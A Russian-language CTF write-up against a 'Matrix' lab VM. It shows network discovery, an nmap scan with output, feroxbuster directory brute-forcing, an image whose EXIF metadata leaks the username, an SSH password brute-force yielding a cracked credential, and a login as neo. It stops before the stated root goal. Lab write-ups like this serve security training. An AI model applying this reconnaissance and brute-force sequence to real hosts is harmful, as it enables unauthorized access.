Цель - получить флаг(получить права доступа пользователя root)

Решение:

1.Узнаём IP адрес жертвы:
```bash
  sudo netdiscover -r 10.0.2.0/24
```
10.0.2.24

2.Сканируем порты жертвы:
```bash
  nmap -sS -sC -sV -p- -v 10.0.2.24 -oN MatrixCTF.md
```
```bash
  Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-08 00:16 -0400
  NSE: Loaded 158 scripts for scanning.
  NSE: Script Pre-scanning.
  Initiating NSE at 00:16
  Completed NSE at 00:16, 0.00s elapsed
  Initiating NSE at 00:16
  Completed NSE at 00:16, 0.00s elapsed
  Initiating NSE at 00:16
  Completed NSE at 00:16, 0.00s elapsed
  Initiating ARP Ping Scan at 00:16
  Scanning 10.0.2.24 [1 port]
  Completed ARP Ping Scan at 00:16, 0.03s elapsed (1 total hosts)
  Initiating Parallel DNS resolution of 1 host. at 00:16
  Completed Parallel DNS resolution of 1 host. at 00:16, 2.01s elapsed
  Initiating SYN Stealth Scan at 00:16
  Scanning 10.0.2.24 [65535 ports]
  Discovered open port 21/tcp on 10.0.2.23
  Discovered open port 22/tcp on 10.0.2.23
  Discovered open port 2222/tcp on 10.0.2.23
  Completed SYN Stealth Scan at 00:17, 7.65s elapsed (65535 total ports)
  Initiating Service scan at 00:17
  Scanning 3 services on 10.0.2.23
  Completed Service scan at 00:17, 11.03s elapsed (3 services on 1 host)
  NSE: Script scanning 10.0.2.23.
  Initiating NSE at 00:17
  Completed NSE at 00:17, 30.02s elapsed
  Initiating NSE at 00:17
  Completed NSE at 00:17, 0.07s elapsed
  Initiating NSE at 00:17
  Completed NSE at 00:17, 0.00s elapsed
  Nmap scan report for 10.0.2.24
  Host is up (0.00021s latency).
  Not shown: 65532 closed tcp ports (reset)
  PORT     STATE SERVICE VERSION
  21/tcp   open  ftp     vsftpd 3.0.2
  22/tcp   open  ssh     OpenSSH 6.6.1p1 Ubuntu 2ubuntu2.13 (Ubuntu Linux; protocol 2.0)
  | ssh-hostkey: 
  |   1024 57:73:54:b9:a1:3d:d8:63:66:d7:22:06:d8:32:b7:d1 (DSA)
  |   2048 16:c0:a6:fc:73:69:9e:e5:86:d2:23:9b:a2:a3:00:f2 (RSA)
  |   256 f7:c9:c9:fc:fb:12:d5:0a:9d:39:ee:e2:af:a1:7d:42 (ECDSA)
  |_  256 08:f1:e5:39:72:2b:a4:90:83:62:2c:73:9b:0d:fe:e9 (ED25519)
  2222/tcp open  http    Apache httpd 2.4.7 ((Ubuntu))
  |_ssh-hostkey: ERROR: Script execution failed (use -d to debug)
  | http-methods: 
  |_  Supported Methods: OPTIONS GET HEAD POST
  |_http-title: Welcome to the Matrix
  |_http-server-header: Apache/2.4.7 (Ubuntu)
  MAC Address: 08:00:27:16:87:3A (Oracle VirtualBox virtual NIC)
  Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
  
  NSE: Script Post-scanning.
  Initiating NSE at 00:17
  Completed NSE at 00:17, 0.00s elapsed
  Initiating NSE at 00:17
  Completed NSE at 00:17, 0.00s elapsed
  Initiating NSE at 00:17
  Completed NSE at 00:17, 0.00s elapsed
  Read data files from: /usr/share/nmap
  Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
  Nmap done: 1 IP address (1 host up) scanned in 51.21 seconds
             Raw packets sent: 65536 (2.884MB) | Rcvd: 65536 (2.621MB)
```

3.Смотрим найденный http по 2222:
Ничего особенного тут не нашли
Тогда пробрутим наш url:
```bash
   ___  ___  __   __     __      __         __   ___
  |__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
  |    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
  by Ben "epi" Risher 🤓                 ver: 2.13.1
  ───────────────────────────┬──────────────────────
   🎯  Target Url            │ http://10.0.2.24:2222/
   🚩  In-Scope Url          │ 10.0.2.24
   🚀  Threads               │ 50
   📖  Wordlist              │ /usr/share/feroxbuster/raft-medium-directories.txt
   👌  Status Codes          │ All Status Codes!
   💥  Timeout (secs)        │ 7
   🦡  User-Agent            │ feroxbuster/2.13.1
   💉  Config File           │ /etc/feroxbuster/ferox-config.toml
   🔎  Extract Links         │ true
   🏁  HTTP methods          │ [GET]
   🔃  Recursion Depth       │ 4
  ───────────────────────────┴──────────────────────
   🏁  Press [ENTER] to use the Scan Management Menu™
  ──────────────────────────────────────────────────
  404      GET        9l       32w        -c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
  403      GET       10l       30w        -c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
  200      GET       78l      239w     2454c http://10.0.2.24:2222/
  301      GET        9l       28w      313c http://10.0.2.24:2222/hidden => http://10.0.2.24:2222/hidden/
  404      GET        9l       33w      287c http://10.0.2.24:2222/Style%20Library
  404      GET        9l       34w      289c http://10.0.2.24:2222/neuf%20giga%20photo
  404      GET        9l       34w      296c http://10.0.2.24:2222/hidden/neuf%20giga%20photo
  404      GET        9l       33w      295c http://10.0.2.24:2222/hidden/Web%20References
  404      GET        9l       33w      285c http://10.0.2.24:2222/Donate%20Cash
  404      GET        9l       33w      292c http://10.0.2.24:2222/hidden/Donate%20Cash
  404      GET        9l       33w      289c http://10.0.2.24:2222/hidden/Site%20Map
  404      GET        9l       33w      283c http://10.0.2.24:2222/Gift%20Form
  404      GET        9l       33w      284c http://10.0.2.24:2222/New%20Folder
  404      GET        9l       33w      293c http://10.0.2.24:2222/hidden/Bequest%20Gift
  404      GET        9l       33w      291c http://10.0.2.24:2222/hidden/New%20Folder
  404      GET        9l       33w      292c http://10.0.2.24:2222/hidden/Site%20Assets
  [####################] - 17s    60002/60002   0s      found:14      errors:2261   
  [####################] - 16s    30000/30000   1837/s  http://10.0.2.24:2222/ 
  [####################] - 16s    30000/30000   1863/s  http://10.0.2.24:2222/hidden/
```
Посмотрим директорию /hidden:
Вот что на странице разработчика
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>follow the white rabbit</title>
    <style>
        body {
            background-color: black;
            color: #00FF00; /* Matrix green */
            font-family: 'Courier New', Courier, monospace;
            text-align: center;
            padding: 50px;
            margin: 0;
        }
        pre {
            white-space: pre-wrap; 
            font-size: 1.5em; 
            line-height: 1.2em; 
        }
    </style>
</head>
<body>
    <pre>
                    (`.         ,-,
                    ` `.    ,;' /
                     `.  ,'/ .'
                      `. X /.'
            .-;--''--.._` ` (
          .'            /   `
         ,           ` '   Q '
         ,         ,   `._    \
      ,.|         '     `-.;_'
      :  . `  ;    `  ` --,.._;
       ' `    ,   )   .'
          `._ ,  '   /_
             ; ,''-,;' ``-
              ``-..__``--`

              <!-- The truth is hidden in the details. Remember, it's all about perception. Follow the white rabbit, and look closer.
                wh1t3R.jpg
              -->
    </pre>
</body>
</html>
Скачаем wh1t3R.jpg и посмотрим её метаданные:
```bash
  exiftool wh1t3R.jpg

  ExifTool Version Number         : 13.55
  File Name                       : rabbit.jpg
  Directory                       : .
  File Size                       : 38 kB
  File Modification Date/Time     : 2026:08:08 00:23:10-04:00
  File Access Date/Time           : 2026:08:08 00:23:42-04:00
  File Inode Change Date/Time     : 2026:08:08 00:23:10-04:00
  File Permissions                : -rw-rw-r--
  File Type                       : JPEG
  File Type Extension             : jpg
  MIME Type                       : image/jpeg
  JFIF Version                    : 1.01
  Resolution Unit                 : None
  X Resolution                    : 1
  Y Resolution                    : 1
  XMP Toolkit                     : Image::ExifTool 9.46
  Author                          : user: neo
  Comment                         : follow the white rabbit...
  Image Width                     : 564
  Image Height                    : 564
  Encoding Process                : Progressive DCT, Huffman coding
  Bits Per Sample                 : 8
  Color Components                : 1
  Image Size                      : 564x564
  Megapixels                      : 0.318
```
Нашли в юзерах neo => можно попробовать пробрутить пароль по ssh соединению:
(если использовать файл rockyou.txt, то брутфорс будет идти довольно долго)
Вывело neo:iknowkungfu
Итог:
```bash
  ssh neo@10.0.2.24              
  ** WARNING: connection is not using a post-quantum key exchange algorithm.
  ** This session may be vulnerable to "store now, decrypt later" attacks.
  ** The server may need to be upgraded. See https://openssh.com/pq.html
  neo@10.0.2.24's password: 
  Welcome to Ubuntu 14.04.6 LTS (GNU/Linux 4.4.0-142-generic x86_64)
  
   * Documentation:  https://help.ubuntu.com/
  
    System information as of Sun Aug  9 12:17:42 +04 2026
  
    System load: 0.0               Memory usage: 1%   Processes:       88
    Usage of /:  6.1% of 22.51GB   Swap usage:   0%   Users logged in: 0
  
    Graph this data and manage this system at:
      https://landscape.canonical.com/
  
  Your Hardware Enablement Stack (HWE) is supported until April 2019.
  Last login: Sat Aug  8 18:51:31 2026 from 10.0.2.15
  neo@matrix:~$
```


